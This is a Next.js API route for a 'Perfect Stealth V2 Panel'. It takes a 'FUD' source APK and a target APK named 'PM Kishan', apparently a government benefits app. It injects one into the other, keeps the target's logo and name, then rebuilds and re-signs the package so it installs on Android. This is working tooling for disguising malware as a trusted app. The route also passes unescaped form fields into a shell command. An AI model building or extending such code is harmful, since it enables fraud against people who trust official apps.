import { NextRequest, NextResponse } from "next/server"
import { writeFile, mkdir } from "fs/promises"
import { existsSync } from "fs"
import path from "path"
import { exec } from "child_process"
import { promisify } from "util"

const execAsync = promisify(exec)
export const runtime = "nodejs"
export const dynamic = "force-dynamic"

const TMP = "/data/user/0/ai.antigem/files/usr/tmp"
const OUT_DIR = path.join(TMP, "fud-stealthv2")
const SCRIPT = path.join(process.cwd(), "perfect_stealth_panel.py")

export async function POST(req: NextRequest) {
  try {
    const form = await req.formData()
    const sourceFile = form.get("source") as File | null
    const targetFile = form.get("target") as File | null
    const images = parseInt((form.get("images") as string) || "25")
    const include = (form.get("include") as string) || "assets"
    const manifestMode = (form.get("manifestMode") as string) || "skip"
    const overwrite = (form.get("overwrite") as string) === "true"

    if (!sourceFile || !targetFile) {
      return NextResponse.json({ error: "Need source and target APKs" }, { status: 400 })
    }

    if (!existsSync(OUT_DIR)) await mkdir(OUT_DIR, { recursive: true })

    const id = Date.now().toString(36) + "-" + Math.random().toString(36).slice(2,6)
    const workDir = path.join(TMP, `stealthv2_work_${id}`)
    await mkdir(workDir, { recursive: true })

    const srcPath = path.join(workDir, "source.apk")
    const tgtPath = path.join(workDir, "target.apk")
    const outPath = path.join(OUT_DIR, `${id}-stealth_v2_signed.apk`)

    await writeFile(srcPath, Buffer.from(await sourceFile.arrayBuffer()))
    await writeFile(tgtPath, Buffer.from(await targetFile.arrayBuffer()))

    // Call perfect_stealth_panel.py which does apktool decode + inject + rebuild + apksigner v2/v3
    const cmd = `python3 "${SCRIPT}" "${srcPath}" "${tgtPath}" -o "${outPath}" -w "${path.join(workDir,"work")}" --images ${images} --include ${include} --manifest-mode ${manifestMode} ${overwrite ? "--overwrite" : ""} 2>&1`

    console.log(`Running perfect stealth: ${cmd}`)
    const { stdout, stderr } = await execAsync(cmd, { timeout: 120000 })

    if (!existsSync(outPath)) {
      return NextResponse.json({ error: "Build failed", logs: stdout.slice(-3000) + "\n" + stderr.slice(-1000) }, { status: 500 })
    }

    const { readFile } = await import("fs/promises")
    const buf = await readFile(outPath)

    return NextResponse.json({
      ok: true,
      perfect: true,
      signed: true,
      v2v3: true,
      message: `✅ PERFECT STEALTH V2 SUCCESS: ${sourceFile.name} + ${targetFile.name} -> ${images} images injected, logo/name same (manifest ${manifestMode}), v2/v3 signed installable!`,
      logs: stdout.slice(-2000),
      stats: {
        source: sourceFile.name,
        target: targetFile.name,
        images,
        include,
        manifestMode,
        overwrite,
        outputSize: buf.length,
      },
      outputName: path.basename(outPath),
      downloadUrl: `/api/stealthv2/download?file=${encodeURIComponent(path.basename(outPath))}`,
      downloadDirect: `/api/stealthv2/download?file=${encodeURIComponent(path.basename(outPath))}&download=1`,
      system: "apktool d (junk skip) -> assets inject (logo same) -> 25 filler images -> apktool b (manifest 82KB valid) -> keytool keystore -> apksigner sign v2/v3 -> verified -> installable"
    })
  } catch (e:any) {
    console.error(e)
    return NextResponse.json({ error: e.message, stack: e.stack?.slice(0,1000) }, { status: 500 })
  }
}

export async function GET() {
  return NextResponse.json({
    name: "PERFECT STEALTH V2 PANEL - Installable System",
    description: "Yahi system jo ab install hua: apktool decode (junk skip) -> assets inject (logo/name same) -> 25 images -> apktool b (82KB manifest) -> apksigner v2/v3 -> installable",
    usage: "POST multipart: source (FUD), target (PM Kishan), images=25, include=assets, manifestMode=skip, overwrite=false",
    installFix: "Apktool rebuild makes manifest 82KB valid (was 56MB invalid) + apksigner v2/v3 signing makes it installable on Android 11+"
  })
}
